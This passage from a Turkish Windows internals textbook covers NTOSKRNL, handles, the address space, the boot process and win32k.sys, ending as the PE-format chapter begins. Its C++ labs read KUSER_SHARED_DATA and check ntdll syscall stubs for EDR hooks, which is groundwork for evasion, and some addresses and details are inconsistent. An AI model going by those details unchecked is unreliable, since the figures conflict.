`ntoskrnl.exe` (NT Operating System Kernel), Windows çekirdeğinin ana çalıştırılabilir dosyasıdır. Konumu:

```
C:\Windows\System32\ntoskrnl.exe
```

NTOSKRNL şu ana bileşenleri barındırır:

| Bileşen | Kısaltma | Fonksiyon Prefix'i | Görevi |
|---------|----------|-------------------|--------|
| **Executive** | Ex | `Ex*` | Genel kaynak yönetimi, pool allocation |
| **Object Manager** | Ob | `Ob*` | Handle'lar, nesne isimlendirme, erişim kontrolü |
| **Process Manager** | Ps | `Ps*` | Process/thread oluşturma, sonlandırma |
| **Memory Manager** | Mm | `Mm*` | Sanal bellek, sayfalama, working set |
| **I/O Manager** | Io | `Io*` | Driver stack, IRP'ler, cihaz yönetimi |
| **Security Reference Monitor** | Se | `Se*` | Access check, token yönetimi |
| **Cache Manager** | Cc | `Cc*` | Dosya sistemi cache'i |
| **Configuration Manager** | Cm | `Cm*` | Registry işlemleri |
| **Power Manager** | Po | `Po*` | Güç yönetimi, uyku modları |
| **PnP Manager** | Pnp | `Pnp*` | Tak-çalıştır cihaz yönetimi |
| **Kernel** | Ke | `Ke*` | Thread scheduling, interrupt dispatch, DPC |

> **İsimlendirme Kuralı:** Fonksiyon prefix'i, o fonksiyonun hangi bileşene ait olduğunu söyler. `PsCreateSystemThread()` → Process Manager. `MmAllocateContiguousMemory()` → Memory Manager. `IoCreateDevice()` → I/O Manager. Bu prefix kuralını ezberlemek, WinDbg ile debug yaparken hayat kurtarır.

#### 9.4.2 — Executive vs. Kernel Katmanı

NTOSKRNL kendi içinde iki katmana ayrılır:

```
┌──────────────────────────────────────────────┐
│              EXECUTIVE KATMANI                │
│                                              │
│  Object Manager    Process Manager           │
│  Memory Manager    I/O Manager               │
│  Security RM       Cache Manager             │
│  Configuration Mgr Power Manager             │
│  PnP Manager                                 │
│                                              │
│  Politika kararları alır, yüksek seviye      │
│  yönetim yapar.                              │
├──────────────────────────────────────────────┤
│              KERNEL KATMANI (Ke*)             │
│                                              │
│  Thread Scheduling   Interrupt Dispatch      │
│  DPC Handling        Synchronization         │
│  Exception Dispatch  Context Switching       │
│                                              │
│  Düşük seviye, donanıma yakın mekanizmalar.  │
│  HAL ile doğrudan iletişim kurar.            │
└──────────────────────────────────────────────┘
```

**Executive**, politika kararları alır: "Bu process'in bu dosyaya erişim yetkisi var mı?"
**Kernel**, mekanizmaları sağlar: "Thread context switch'i şimdi yap", "Bu interrupt'ı işle."

#### 9.4.3 — Çekirdek Nesneleri (Kernel Objects) ve Handle Sistemi

Windows'ta neredeyse her kaynak bir **kernel nesnesidir**: process, thread, dosya, mutex, event, registry key, device...

Her nesne bir `OBJECT_HEADER` yapısıyla sarılır:

```
Bellek düzeni:

┌────────────────────────────┐ → Düşük adres
│    OBJECT_HEADER_*_INFO    │ → İsteğe bağlı ek başlıklar
├────────────────────────────┤
│      OBJECT_HEADER         │ → HandleCount, PointerCount, TypeIndex
├────────────────────────────┤
│      OBJECT_BODY           │ → Nesnenin kendisi (ör: EPROCESS, FILE_OBJECT)
└────────────────────────────┘ → Yüksek adres
```

User-mode programlar kernel nesnelerine **doğrudan pointer ile erişemez**. Bunun yerine **handle** denilen bir indeks numarası alırlar:

```cpp
// User-mode'da handle kullanımı:
HANDLE hFile = CreateFile(L"test.txt", ...);  
// hFile = 0x00000084 (bir indeks numarası)
// Bu numara, process'in handle tablosundaki bir girişe karşılık gelir.
// Giriş → kernel belleğindeki FILE_OBJECT'e işaret eder.

// Process KAPANMADAN her handle CloseHandle() ile kapatılmalıdır:
CloseHandle(hFile);
```

```
Process'in Handle Tablosu (Kernel bellekte):

Handle     Nesne Adresi              Erişim Hakları
══════     ═══════════════════        ══════════════
0x0004  →  0xFFFF8A0234560000 (Event)    SYNCHRONIZE
0x0008  →  0xFFFF8A0234570000 (File)     READ | WRITE
0x000C  →  0xFFFF8A0234580000 (Thread)   TERMINATE
0x0084  →  0xFFFF8A0234590000 (File)     READ ← hFile bu
...
```

Handle'lar her zaman 4'ün katıdır (0x0004, 0x0008, 0x000C...). Handle 0x0000 geçersizdir.

### 🏭 Atölye: Kernel Bileşenlerini Listeleme

```cpp
// kernel_info.cpp — Windows çekirdeğiyle ilgili temel bilgileri topla
// Derleme: cl /EHsc /W4 kernel_info.cpp
// Not: Bazı bilgiler için yönetici yetkisi gerekebilir

#include <Windows.h>
#include <iostream>
#include <string>

// NtQuerySystemInformation için gerekli tanımlar
// (Bölüm 13'te undocumented NTAPI'yi detaylı işleyeceğiz)
typedef LONG NTSTATUS;
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)

// SystemBasicInformation yapısı (class = 0)
typedef struct _SYSTEM_BASIC_INFORMATION {
    ULONG Reserved;
    ULONG TimerResolution;
    ULONG PageSize;                    // Sayfa boyutu (genellikle 4096)
    ULONG NumberOfPhysicalPages;       // Toplam fiziksel sayfa sayısı
    ULONG LowestPhysicalPageNumber;
    ULONG HighestPhysicalPageNumber;
    ULONG AllocationGranularity;       // VirtualAlloc granülarity (65536)
    ULONG_PTR MinimumUserModeAddress;  // User-mode alt sınır (0x10000)
    ULONG_PTR MaximumUserModeAddress;  // User-mode üst sınır
    ULONG_PTR ActiveProcessorsAffinityMask;
    CCHAR NumberOfProcessors;          // İşlemci sayısı
} SYSTEM_BASIC_INFORMATION;

// NtQuerySystemInformation fonksiyon pointer tipi
typedef NTSTATUS(NTAPI* pNtQuerySystemInformation)(
    ULONG SystemInformationClass, // Hangi bilgi sınıfı isteniyor
    PVOID SystemInformation,      // Sonucun yazılacağı buffer
    ULONG SystemInformationLength,// Buffer boyutu
    PULONG ReturnLength           // Gerçekte yazılan byte sayısı
);

int main() {
    std::cout << "=== Windows Cekirdek Bilgileri ===" << std::endl;

    // 1. NTDLL'i yükle ve NtQuerySystemInformation'ı bul
    // Her process'te ntdll.dll zaten yüklüdür, GetModuleHandle yeterli.
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) {
        std::cerr << "ntdll.dll bulunamadi!" << std::endl;
        return 1;
    }

    // GetProcAddress: DLL'den fonksiyon adresini al
    // "NtQuerySystemInformation" → ntdll.dll'deki sembol adı
    auto NtQuerySystemInformation = reinterpret_cast<pNtQuerySystemInformation>(
        GetProcAddress(hNtdll, "NtQuerySystemInformation")
    );

    if (!NtQuerySystemInformation) {
        std::cerr << "NtQuerySystemInformation bulunamadi!" << std::endl;
        return 1;
    }

    // 2. Temel sistem bilgilerini sorgula (class = 0)
    SYSTEM_BASIC_INFORMATION sbi{};
    NTSTATUS status = NtQuerySystemInformation(
        0,              // SystemBasicInformation
        &sbi,           // Sonuc buffer
        sizeof(sbi),    // Buffer boyutu
        nullptr         // ReturnLength (ihtiyacimiz yok)
    );

    if (status == STATUS_SUCCESS) {
        std::cout << "\n--- Temel Sistem Bilgileri ---" << std::endl;
        std::cout << "Sayfa Boyutu          : " << sbi.PageSize 
                  << " byte" << std::endl;
        std::cout << "Fiziksel Sayfa Sayisi : " << sbi.NumberOfPhysicalPages 
                  << std::endl;
        std::cout << "Toplam Fiziksel RAM   : " 
                  << (static_cast<unsigned long long>(sbi.NumberOfPhysicalPages) 
                      * sbi.PageSize / 1024 / 1024) 
                  << " MB" << std::endl;
        std::cout << "Islemci Sayisi        : " 
                  << static_cast<int>(sbi.NumberOfProcessors) << std::endl;
        std::cout << "Allocation Granularity: " 
                  << sbi.AllocationGranularity << " byte" << std::endl;
        std::cout << "Min User Adres        : 0x" << std::hex 
                  << sbi.MinimumUserModeAddress << std::endl;
        std::cout << "Max User Adres        : 0x" << std::hex 
                  << sbi.MaximumUserModeAddress << std::endl;
    } else {
        std::cerr << "NtQuerySystemInformation basarisiz: 0x" 
                  << std::hex << status << std::endl;
    }

    // 3. Kernel modül bilgisi: ntoskrnl.exe adresi
    // Bu bilgiyi almak için SystemModuleInformation (class = 11) kullanılır
    // Ancak bu daha karmaşık — Bölüm 13'te detaylı işleyeceğiz.
    
    std::cout << std::dec; // hex modundan çık
    std::cout << "\n--- Sistem Dizinleri ---" << std::endl;
    
    char sysDir[MAX_PATH];
    GetSystemDirectoryA(sysDir, MAX_PATH);
    std::cout << "System32 : " << sysDir << std::endl;
    
    char winDir[MAX_PATH];
    GetWindowsDirectoryA(winDir, MAX_PATH);
    std::cout << "Windows  : " << winDir << std::endl;

    // 4. ntoskrnl.exe, hal.dll, win32k.sys varlık kontrolü
    std::cout << "\n--- Cekirdek Dosyalari ---" << std::endl;
    const char* kernelFiles[] = {
        "\\ntoskrnl.exe",
        "\\hal.dll",
        "\\ci.dll",
        "\\drivers\\ntfs.sys",
        "\\drivers\\tcpip.sys"
    };

    for (const auto& file : kernelFiles) {
        std::string fullPath = std::string(sysDir) + file;
        DWORD attrs = GetFileAttributesA(fullPath.c_str());
        std::cout << (attrs != INVALID_FILE_ATTRIBUTES ? "[MEVCUT]" : "[YOK   ]")
                  << " " << fullPath << std::endl;
    }

    return 0;
}
```

---

## 9.5 — Windows Adres Uzayı: Kullanıcı ve Çekirdek Bölümleri

### 🏘️ Köylü Mantığı

Bir sınıfta öğrencilere dolap verildiğini düşünün. Her öğrenci kendi dolabını kullanabilir, başkasının dolabını açamaz. Ama okulun yönetim odası var — oraya sadece öğretmenler ve müdür girebilir.

Windows'ta her process kendi "dolaplarına" (user-mode bellek) sahiptir. Ve hepsinin göremediği ama paylaştığı bir "yönetim odası" (kernel-mode bellek) vardır.

### 🔬 Teknik Derinlik

#### 9.5.1 — 64-bit Windows Adres Uzayı

```
64-bit Windows Sanal Adres Uzayı (her process için):

0x0000'0000'0000'0000 ┐
                      │  NULL pointer guard (erişilemez)
0x0000'0000'0000'FFFF ┘
                      
0x0000'0000'0001'0000 ┐
                      │  USER-MODE ALANI (128 TB)
                      │  
                      │  Process'in kendi kodu, verileri, heap, stack,
                      │  DLL'ler, memory-mapped dosyalar
                      │
0x0000'7FFF'FFFF'FFFF ┘

0x0000'8000'0000'0000 ┐
                      │  KANONIK OLMAYAN ADRESLER
                      │  (Erişilemez boşluk — CPU donanım kısıtı)
                      │
0xFFFF'7FFF'FFFF'FFFF ┘

0xFFFF'8000'0000'0000 ┐
                      │  KERNEL-MODE ALANI (128 TB)
                      │
                      │  ntoskrnl.exe, hal.dll, sürücüler,
                      │  kernel heap, system PTE, paged/nonpaged pool,
                      │  HAL, PFN database
                      │
0xFFFF'FFFF'FFFF'FFFF ┘
```

**Neden "kanonik olmayan adresler"?** x86-64 mimarisi 64-bit adres kullanmasına rağmen, mevcut CPU'lar sadece **48-bit** (bazı yeni CPU'larda 57-bit, LA57) fiziksel adresleme destekler. 48-bit için üst 16 bit, 47. bitin kopyası olmalıdır (sign extension). Bu kurala uymayan adresler "non-canonical" olarak reddedilir.

#### 9.5.2 — User-Mode Bellek Haritası (Tipik Bir Process)

```
User-mode belleğin tipik düzeni (bir process için):

0x0000'0000'0001'0000 ┐
                      │  EXE Image (program kodu ve verileri)
0x0000'0000'0014'0000 ┘

0x0000'0000'0100'0000 ┐
                      │  Process Heap
0x0000'0000'0200'0000 ┘

0x0000'7FF6'0000'0000 ┐
                      │  DLL'ler (ntdll.dll, kernel32.dll, vs.)
0x0000'7FFF'0000'0000 ┘

0x0000'XXXX'XXXX'XXXX ┐
                      │  Thread Stack'leri (her thread'in kendi stack'i)
                      │  (Her stack varsayılan 1 MB, stack guard page ile)
                      │

0x0000'7FFE'0000'0000     SharedUserData (KUSER_SHARED_DATA)
                          ← Kernel ve user-mode arasında paylaşılan sayfa
                          ← Sistem zamanı, tick count vs. burada
```

**SharedUserData:** `0x7FFE0000` adresinde bulunan özel bir sayfadır. Hem kernel hem user-mode tarafından okunabilir. Sistem zamanı, tick count, CPU feature bilgisi gibi sık erişilen verileri barındırır. Syscall yapmadan bu bilgilere erişmeyi sağlar.

```cpp
// SharedUserData'ya erişim (Ring 3'ten):
// KUSER_SHARED_DATA yapısı her zaman 0x7FFE0000 adresindedir
auto* ksd = reinterpret_cast<KUSER_SHARED_DATA*>(0x7FFE0000);
// ksd->NtMajorVersion → Windows major version
// ksd->NtMinorVersion → Windows minor version
// ksd->TickCountMultiplier → uptime hesaplama için
```

---

## 9.6 — Windows Boot Süreci: Güç Düğmesinden Masaüstüne

### 🏘️ Köylü Mantığı

Bir arabanın çalıştırılma süreci gibi düşünün:
1. **Anahtarı çevirirsiniz** → BIOS/UEFI (donanım başlatma)
2. **Marş motoru çalışır** → Bootloader (winload.efi)
3. **Motor ateşlenir** → ntoskrnl.exe yüklenir, çekirdek başlar
4. **Yağ basıncı, su sıcaklığı kontrol edilir** → Servisler ve sürücüler başlatılır
5. **Araba kullanıma hazır** → Login ekranı, masaüstü

### 🔬 Teknik Derinlik

```
Güç düğmesine basıldı
│
▼
[1] UEFI Firmware (eski: BIOS)
    → POST (Power-On Self Test) yapılır
    → Donanım başlatılır (RAM, CPU, temel I/O)
    → EFI System Partition'daki bootloader bulunur
│
▼
[2] Windows Boot Manager (bootmgfw.efi)
    → BCD (Boot Configuration Data) okunur
    → Hangi Windows kurulumunun başlatılacağı belirlenir
    → Secure Boot doğrulaması yapılır
│
▼
[3] Windows OS Loader (winload.efi)
    → ntoskrnl.exe diskten belleğe yüklenir
    → hal.dll yüklenir
    → boot-start sürücüler yüklenir (disk, dosya sistemi)
    → SYSTEM registry hive yüklenir
    → Kontrolü ntoskrnl.exe'ye devreder
│
▼
[4] NTOSKRNL.EXE Başlatma (Phase 0 — tek işlemcili)
    → KiSystemStartup() çalışır
    → Memory Manager initialize edilir (MmInitSystem)
    → Object Manager initialize edilir
    → Security Reference Monitor initialize edilir
    → Process Manager → "System" process (PID 4) oluşturulur
│
▼
[5] NTOSKRNL.EXE Başlatma (Phase 1 — çok işlemcili)
    → I/O Manager initialize edilir (IoInitSystem)
    → Tüm boot-start ve system-start sürücüler yüklenir
    → ExInitializePhase1() çalışır
    → Smss.exe (Session Manager) başlatılır
│
▼
[6] SMSS.EXE (Session Manager Subsystem)
    → Sayfa dosyası (pagefile.sys) oluşturulur
    → Registry'nin kalan hive'ları yüklenir
    → Csrss.exe (Client/Server Runtime) başlatılır
    → Wininit.exe başlatılır (Session 0)
    → Winlogon.exe başlatılır (Session 1)
│
▼
[7] WININIT.EXE ve WINLOGON.EXE
    → Services.exe (Service Control Manager) → tüm Windows servisleri
    → Lsass.exe (Local Security Authority) → kimlik doğrulama
    → Winlogon → LogonUI.exe → Login ekranı gösterilir
│
▼
[8] Kullanıcı Oturum Açar
    → Lsass kimliği doğrular
    → Userinit.exe çalışır → explorer.exe başlatılır
    → Masaüstü hazır ✓
```

**Her adımda sistem daha ayrıcalıklı koddan daha az ayrıcalıklı koda geçiş yapar.** UEFI firmware tam donanım erişimine sahiptir. Bootloader daha kısıtlıdır. Kernel Ring 0'dadır ama kendi kurallarına uyar. Ve en sonunda user-mode programlar Ring 3'te çalışır.

---

## 9.7 — Win32k.sys: GUI'nin Çekirdek Tarafı

### 🔬 Teknik Derinlik

Windows'un grafik alt sistemi (pencereler, mesajlar, GDI) performans nedeniyle **çekirdekte** çalışır. `win32k.sys` bu iş için yüklenen kernel-mode sürücüdür.

```
Kullanıcı tıklama yapıyor
│
▼
[Hardware] → Klavye/Fare interrupt'ı → HAL → Kernel input stack
│
▼
win32k.sys (Ring 0):
│ → Raw Input Thread mesajı alır
│ → Hangi pencereye ait olduğunu belirler (hit testing)
│ → Mesaj kuyruğuna (message queue) WM_LBUTTONDOWN ekler
│
▼
User32.dll (Ring 3):
│ → GetMessage() / PeekMessage() ile mesajı alır
│ → DispatchMessage() ile pencere prosedürüne iletir
│
▼
Uygulamanın WndProc fonksiyonu çalışır
```

**Neden çekirdekte?** Performans. Windows NT'nin ilk sürümlerinde (3.1, 3.5) GDI tamamen user-mode'daydı. Ancak grafik işlemleri için sürekli Ring 3 ↔ Ring 0 geçişi yapılması ciddi performans kaybına neden oluyordu. Windows NT 4.0'da GDI ve pencere yönetimi kernel'e taşındı.

> **Güvenlik Etkisi:** `win32k.sys`, tarihsel olarak Windows'un **en çok exploit edilen** bileşenlerinden biridir. Kernel'de çalışan GUI kodu, saldırı yüzeyini dramatik şekilde artırır. Microsoft, Windows 10'dan itibaren "Win32k Filtering" ile bu yüzeyi azaltmaya çalışmaktadır.

---

## 9.8 — Bölüm Özeti ve Çıkarımlar

| Kavram | Tanım | Kritik Detay |
|--------|-------|-------------|
| **Ring 0** | Kernel Mode — tam yetki | Tüm CPU talimatlarına, tüm belleğe erişim |
| **Ring 3** | User Mode — kısıtlı yetki | Sadece kendi belleğine erişim, ayrıcalıklı talimatlar yasak |
| **System Call** | Ring 3 → Ring 0 geçiş mekanizması | `SYSCALL` talimatı, ~150-1000 CPU cycle maliyeti |
| **NTDLL.DLL** | System call stub katmanı | Her NT fonksiyonunun user-mode giriş noktası |
| **SSDT** | Syscall numarası → kernel fonksiyon adresi tablosu | ~512 giriş, sürüme göre numaralar değişir |
| **HAL** | Donanım soyutlama katmanı | IRQL, timer, interrupt yönetimi |
| **NTOSKRNL** | Windows çekirdek çalıştırılabilir dosyası | Executive + Kernel katmanı, tüm Nt* fonksiyonları |
| **Handle** | Kernel nesnesine dolaylı erişim indeksi | 4'ün katı, user-mode → kernel nesnesi köprüsü |
| **KUSER_SHARED_DATA** | Kernel-user paylaşımlı sayfa | 0x7FFE0000, syscall olmadan sistem bilgisi |
| **Win32k.sys** | GUI kernel sürücüsü | Pencere yönetimi ve GDI, büyük saldırı yüzeyi |

### Temel Çıkarımlar:

1. **Her şey Ring 0/3 ayrımı üzerine kuruludur.** Bu ayrımı anlamadan Windows security, driver development veya malware analizi yapamazsınız.

2. **System call performans maliyetini bilmek**, neden bazı bilgilerin SharedUserData'da tutulduğunu, neden bazı kütüphanelerin syscall sayısını minimize ettiğini anlamanızı sağlar.

3. **NTDLL, güvenliğin en kritik noktasıdır.** AV/EDR'lar burada hook atar, saldırganlar bu hook'ları atlatmaya çalışır. Kitabın son kısımlarında bu savaş alanını ayrıntıyla keşfedeceğiz.

4. **IRQL yönetimi**, kernel driver yazarken en sık yapılan hataların kaynağıdır. DISPATCH_LEVEL'da pageable belleğe erişmek = garanti mavi ekran.

5. **Syscall numaraları sürüme göre değişir.** Bu yüzden production kodda asla hardcoded syscall numarası kullanmayın — ntdll üzerinden geçin.

---

### 📚 İleri Okuma ve Araçlar

| Kaynak | Açıklama |
|--------|----------|
| **Windows Internals 7th Ed.** (Yosifovich, Russinovich, Solomon, Ionescu) | Bu konunun kutsal kitabı |
| **WinDbg Preview** (Microsoft Store'dan bedava) | Kernel debugging aracı |
| **Process Explorer** (Sysinternals) | Process detaylarını görmek için |
| **x64dbg** | User-mode debugging, ntdll stub'larını incelemek |
| **Process Monitor** | Syscall'ları gerçek zamanlı izlemek |
| **Vergilius Project** (vergiliusproject.com) | Windows kernel yapılarının online dokümantasyonu |
| **Geoff Chappell** (geoffchappell.com) | Undocumented Windows yapıları |

---

## 9.9 — 🏭 Proje: System Architecture Explorer

Bu proje, bölümde öğrendiğiniz kavramları **elle** doğrulamanızı sağlar. KUSER_SHARED_DATA'dan syscall yapmadan bilgi okur, user/kernel mode adres sınırlarını gösterir ve aktif syscall mekanizmasını tespit eder.

```cpp
// system_arch_explorer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 system_arch_explorer.cpp
//
// Bu program Ring 0/3 ayrımını, KUSER_SHARED_DATA'yı ve
// syscall mekanizmasını pratik olarak doğrular.

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstdint>
#include <intrin.h>
#include <string>

// KUSER_SHARED_DATA her zaman bu adreste (user-mode'dan okunabilir)
static constexpr uintptr_t KUSER_SHARED_DATA_ADDR = 0x7FFE0000;

// KUSER_SHARED_DATA'nın önemli offset'leri
struct SharedDataFields {
    uint32_t tickCount;           // offset 0x320 — TickCountLowDeprecated
    uint32_t ntMajorVersion;      // offset 0x26C
    uint32_t ntMinorVersion;      // offset 0x270
    uint32_t ntBuildNumber;       // offset 0x260
};

SharedDataFields ReadSharedData() {
    SharedDataFields f = {};
    auto* base = reinterpret_cast<uint8_t*>(KUSER_SHARED_DATA_ADDR);
    
    // Doğrudan bellek okuması — syscall YOK!
    f.ntMajorVersion = *reinterpret_cast<uint32_t*>(base + 0x26C);
    f.ntMinorVersion = *reinterpret_cast<uint32_t*>(base + 0x270);
    f.ntBuildNumber  = *reinterpret_cast<uint32_t*>(base + 0x260);
    f.tickCount      = *reinterpret_cast<uint32_t*>(base + 0x320);
    return f;
}

// Syscall mekanizmasını tespit et (CPUID ile)
std::string DetectSyscallMechanism() {
    int info[4];
    __cpuid(info, 0x80000001);
    bool hasSyscall = (info[3] >> 11) & 1;  // EDX bit 11: SYSCALL/SYSRET
    
    __cpuid(info, 1);
    bool hasSysenter = (info[3] >> 11) & 1;  // EDX bit 11: SEP (SYSENTER)
    
    if (hasSyscall) return "SYSCALL/SYSRET (x64 — modern)";
    if (hasSysenter) return "SYSENTER/SYSEXIT (x86 legacy)";
    return "INT 2E (cok eski)";
}

// User/Kernel adres sınırını belirle
void ShowAddressBoundary() {
    SYSTEM_INFO si;
    GetNativeSystemInfo(&si);
    
    auto minApp = reinterpret_cast<uintptr_t>(si.lpMinimumApplicationAddress);
    auto maxApp = reinterpret_cast<uintptr_t>(si.lpMaximumApplicationAddress);
    
    std::cout << "\n-- User/Kernel Adres Siniri --" << std::endl;
    std::cout << "  User-mode aralik      : 0x" << std::hex 
              << minApp << " — 0x" << maxApp << std::dec << std::endl;
    std::cout << "  Kernel-mode baslangic  : 0x" << std::hex 
              << (maxApp + 1) << std::dec << std::endl;
    std::cout << "  Toplam user-mode alan  : " 
              << ((maxApp - minApp) / (1024ULL*1024*1024)) << " GB" << std::endl;
    
    // Kernel belleğe erişim denemesi (beklenen: erişim ihlali)
    std::cout << "\n  Kernel bellegine erisim testi:" << std::endl;
    __try {
        volatile uint8_t val = *reinterpret_cast<uint8_t*>(0xFFFFF78000000000ULL);
        (void)val;
        std::cout << "    [!] Erisim basarili — bu NORMAL DEĞİL!" << std::endl;
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        std::cout << "    [+] STATUS_ACCESS_VIOLATION — Ring 3 korumasi calisiyor ✓" 
                  << std::endl;
    }
}

// ntdll syscall stub'ını incele
void InspectSyscallStub() {
    std::cout << "\n-- ntdll Syscall Stub Analizi --" << std::endl;
    
    auto* ntdll = GetModuleHandleA("ntdll.dll");
    if (!ntdll) return;
    
    const char* funcs[] = {
        "NtCreateFile", "NtClose", "NtQuerySystemInformation"
    };
    
    for (auto* name : funcs) {
        auto* addr = reinterpret_cast<uint8_t*>(GetProcAddress(ntdll, name));
        if (!addr) continue;
        
        std::cout << "  " << std::left << std::setw(28) << name << " → ";
        
        // İlk 12 byte'ı göster
        for (int i = 0; i < 12; i++) {
            std::cout << std::hex << std::setfill('0') << std::setw(2) 
                      << (int)addr[i] << " ";
        }
        
        // Syscall numarasını çıkar (4C 8B D1 B8 [XX XX 00 00])
        if (addr[0] == 0x4C && addr[1] == 0x8B && addr[2] == 0xD1 && addr[3] == 0xB8) {
            uint32_t ssn = *reinterpret_cast<uint32_t*>(addr + 4);
            std::cout << " → SSN=0x" << ssn;
        } else {
            std::cout << " → [HOOKED veya FARKLI]";
        }
        std::cout << std::dec << std::setfill(' ') << std::endl;
    }
}

// Syscall maliyetini ölç
void MeasureSyscallCost() {
    std::cout << "\n-- Syscall Maliyet Olcumu --" << std::endl;
    
    // Yöntem 1: KUSER_SHARED_DATA (syscall yok)
    auto start1 = __rdtsc();
    for (int i = 0; i < 10000; i++) {
        volatile auto f = ReadSharedData();
        (void)f;
    }
    auto end1 = __rdtsc();
    auto noSyscall = (end1 - start1) / 10000;
    
    // Yöntem 2: GetTickCount (basit syscall/shared data hybrid)
    auto start2 = __rdtsc();
    for (int i = 0; i < 10000; i++) {
        volatile auto t = GetTickCount64();
        (void)t;
    }
    auto end2 = __rdtsc();
    auto withApi = (end2 - start2) / 10000;
    
    // Yöntem 3: GetSystemInfo (tam syscall)
    SYSTEM_INFO si;
    auto start3 = __rdtsc();
    for (int i = 0; i < 10000; i++) {
        GetNativeSystemInfo(&si);
    }
    auto end3 = __rdtsc();
    auto fullSyscall = (end3 - start3) / 10000;
    
    std::cout << "  KUSER_SHARED_DATA (0 syscall) : ~" << noSyscall << " cycle" << std::endl;
    std::cout << "  GetTickCount64 (hafif)        : ~" << withApi << " cycle" << std::endl;
    std::cout << "  GetNativeSystemInfo (syscall)  : ~" << fullSyscall << " cycle" << std::endl;
    std::cout << "  Syscall overhead              : ~" 
              << (fullSyscall - noSyscall) << " cycle" << std::endl;
}

int main() {
    std::cout << "=== System Architecture Explorer ===" << std::endl;
    std::cout << "(Bolum 9 kavramlarinin pratik dogrulamasi)\n" << std::endl;
    
    // 1. KUSER_SHARED_DATA
    std::cout << "-- KUSER_SHARED_DATA (0x7FFE0000) --" << std::endl;
    auto ksd = ReadSharedData();
    std::cout << "  Windows surum   : " << ksd.ntMajorVersion << "." 
              << ksd.ntMinorVersion << std::endl;
    std::cout << "  Build number    : " << ksd.ntBuildNumber << std::endl;
    std::cout << "  Tick count      : " << ksd.tickCount << " ms" << std::endl;
    std::cout << "  [!] Bu bilgiler syscall OLMADAN okundu ✓" << std::endl;
    
    // 2. Syscall mekanizması
    std::cout << "\n-- Syscall Mekanizmasi --" << std::endl;
    std::cout << "  Aktif mekanizma : " << DetectSyscallMechanism() << std::endl;
    
    // 3. Adres sınırları
    ShowAddressBoundary();
    
    // 4. Syscall stub inceleme
    InspectSyscallStub();
    
    // 5. Maliyet ölçümü
    MeasureSyscallCost();
    
    // Özet
    std::cout << "\n-- Bu Program Ne Kanıtladı --" << std::endl;
    std::cout << "  1. KUSER_SHARED_DATA gerçekten syscall'sız okunabilir" << std::endl;
    std::cout << "  2. User-mode 0x00000000-0x7FFFFFFFFFFF araliginda calisir" << std::endl;
    std::cout << "  3. Kernel adresine erismek ACCESS_VIOLATION verir" << std::endl;
    std::cout << "  4. ntdll fonksiyonlari 'mov r10,rcx; mov eax,SSN' pattern'i kullanir" 
              << std::endl;
    std::cout << "  5. Syscall'in olcülebilir bir CPU cycle maliyeti vardir" << std::endl;
    
    return 0;
}
```

> [!NOTE] **__try / __except Kullanımı**
> Bu program SEH (`__try/__except`) kullanır çünkü kernel adresine erişim denemesi bir donanım exception'ı üretir. SEH kullanmak için `/EHa` bayrağı ile derlemeniz gerekebilir: `cl /EHa /W4 /std:c++17 system_arch_explorer.cpp`

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "SharedData Monitor" (Temel)
`KUSER_SHARED_DATA`'dan ek bilgiler okuyan bir araç yaz:
- Sistem zamanı (`SystemTime` — offset 0x014)
- İşlemci sayısı (`NumberOfPhysicalPages` yakınında)
- Son uyku/uyandırma zamanı
- 2 saniyede bir güncelle ve değişimleri göster
- **İpucu:** Vergilius Project'ten `_KUSER_SHARED_DATA` yapısının tüm alanlarını incele

### Ödev 2: "Syscall Tracer" (Orta)
Belirli bir programı (ör: `notepad.exe`) başlatıp, ntdll'deki syscall stub'larına INT3 breakpoint koyarak hangi syscall'ların çağrıldığını izleyen basit bir tracer yaz:
- `CreateProcess(SUSPENDED)` ile hedefi başlat
- `NtCreateFile`, `NtWriteFile`, `NtClose`'un ilk byte'ına `0xCC` (INT3) yaz
- `DEBUG_EVENT` loop ile `EXCEPTION_BREAKPOINT`'leri yakala
- Her yakalamada fonksiyon adını logla, orijinal byte'ı geri yaz, tek adım at, tekrar breakpoint koy
- **İpucu:** Bölüm 6'daki debugging tekniklerini kullan

### Ödev 3: "Ring Boundary Tester" (İleri)
Ring 0/3 ayrımının ne kadar sağlam olduğunu test eden ve raporlayan araç:
- Çeşitli kernel adreslerine erişim dene (GDT, IDT, SSDT adresleri) → her birinin ACCESS_VIOLATION ürettiğini doğrula
- Privileged instruction dene (ör: `cli`, `hlt` inline asm) → exception'ı yakala
- `RDMSR` / `WRMSR` denemesi → sonucu raporla
- Her testin sonucunu tabloya yaz: `[TEST] [BEKLENEN] [GERÇEKLEŞEN] [SONUÇ]`
- **İpucu:** `__try/__except` ile her testi izole et

---

*Sonraki Bölüm: **Bölüm 10 — PE Formatı Derinlemesine: DOS/NT Header, Section Table, Relocation ve C++ ile PE Parser Yazma***



# BÖLÜM 10: PE Formatı Derinlemesine — DOS/NT Header, Section Table ve Relocation

**"Windows Internals, Cybersecurity ve Modern C++ ile Ustalık"**
**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Windows'ta çalışan her .exe, her .dll, her .sys dosyası aynı formatta paketlenmiştir: PE. Bu formatı okuyabilmek, binary dünyasının anahtarıdır."*

---

## 10.0 — Bu Bölümde Ne Öğreneceksin?

PE (Portable Executable) formatı, Windows'ta çalıştırılabilir dosyaların (.exe, .dll, .sys, .ocx, .scr) iç yapısıdır. Bu bölümün sonunda:

- Bir `.exe` dosyasını hex editörle açıp her byte'ının ne anlama geldiğini okuyabileceksin
- DOS Header, NT Headers, Section Table yapılarını ezbere bileceksin
- RVA (Relative Virtual Address) ile dosya offset'i arasında dönüşüm yapabileceksin
- C++ ile çalışan bir PE parser yazabileceksin
- Malware analizinde PE anomalilerini tespit edebileceksin

---

## 10.1 — PE Formatı Nedir ve Neden Önemlidir?

### 🏘️ Köylü Mantığı

Bir kargo paketi düşünün. Paketin üstünde etiket var: gönderici, alıcı, ağırlık, içindekiler listesi. Kargo şirketi bu etikete bakarak paketi nereye götüreceğini, nasıl taşıyacağını bilir. Etiketi yırtarsanız paket kaybolur.

PE formatı, bir programın "kargo etiketi"dir. Windows loader bu etiketi okur ve:
- Programı belleğe **nereye** yükleyeceğini anlar
- Hangi **DLL'lere** ihtiyaç duyduğunu öğrenir
